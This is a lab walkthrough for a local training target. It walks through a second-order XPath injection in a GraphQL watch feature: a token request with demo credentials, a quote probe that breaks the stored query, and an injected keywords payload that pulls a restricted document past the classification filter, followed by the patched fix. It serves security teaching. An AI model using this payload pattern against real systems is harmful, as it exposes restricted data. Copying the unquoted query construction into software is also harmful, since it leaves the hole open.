# GQL-06 · Document watches: second-order through an input object

**Goal:** get the restricted document DOC-2025-0062 (Firewall Change Procedure (2025)) into the matches of one of
your watches.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0. **API:** GraphQL, `http://127.0.0.1:8780/graphql`.

1. Get an API token, and read the schema (introspection is on): `saveWatch(input: WatchInput!): Watch!`,
   `WatchInput { name, criteria: WatchCriteriaInput! }`, `WatchCriteriaInput { department: String!, keywords: String }`,
   and `Watch.matches`.

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. Save a watch on Marketing procedures. Save the body below as `save.json`:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "mutation ($input: WatchInput!) { saveWatch(input: $input) { id name criteria { department keywords } created } }",
    "variables": {"input": {"name": "Marketing procedures", "criteria": {"department": "MKT", "keywords": "procedure"}}}}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @save.json http://127.0.0.1:8780/graphql
   ```

   The watch comes back as `WCH-1001`.
3. List your watches with their matches (save as `watches.json`):

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "{ myWatches { id name criteria { department keywords } matches { id title updated } } }"}
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' --data @watches.json http://127.0.0.1:8780/graphql
   ```

   One match: DOC-2025-0027, Backup Restore Procedure (2025). The Marketing department also owns the restricted
   Firewall Change Procedure (2025), DOC-2025-0062, which watches never report.
4. Save a watch whose keywords contain a quote:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "mutation ($input: WatchInput!) { saveWatch(input: $input) { id criteria { keywords } } }",
    "variables": {"input": {"name": "Quote test", "criteria": {"department": "MKT", "keywords": "it's"}}}}
   ```

   `saveWatch` succeeds and stores `it's` as given. Run step 3 again: that watch's `matches` is null, with an error
   whose `extensions.code` is `QUERY_ERROR` ("The watch could not be run."), on the path
   `["myWatches", 0, "matches"]`. The stored value breaks the query that runs later: a second-order injection.
5. The watch run builds
   `/registry/document[@classification!='restricted' and department='{department}' and contains(keywords,'{keywords}')]`
   from the stored values. Store keywords that close `contains()` and add an alternative that `and` cannot hold back:

   ```http
   POST /graphql HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: application/json

   {"query": "mutation ($input: WatchInput!) { saveWatch(input: $input) { id criteria { keywords } } }",
    "variables": {"input": {"name": "Firewall", "criteria": {"department": "MKT",
      "keywords": "zz') or @id='DOC-2025-0062' or contains(title,'zz"}}}}
   ```

6. Run step 3 again. The query is now
   `[@classification!='restricted' and department='MKT' and contains(keywords,'zz') or @id='DOC-2025-0062' or contains(title,'zz')]`,
   and the matches of the Firewall watch hold DOC-2025-0062, Firewall Change Procedure (2025). The lab is solved.
7. The patched build validates the criteria when a watch is saved (a department code from the registry; keywords of
   letters, digits, spaces, dots, dashes and underscores) and quotes them with `DOMXPath::quote()` when it runs, so
   the watch saved in step 5 matches nothing after the fix. Resetting the lab deletes every saved watch.
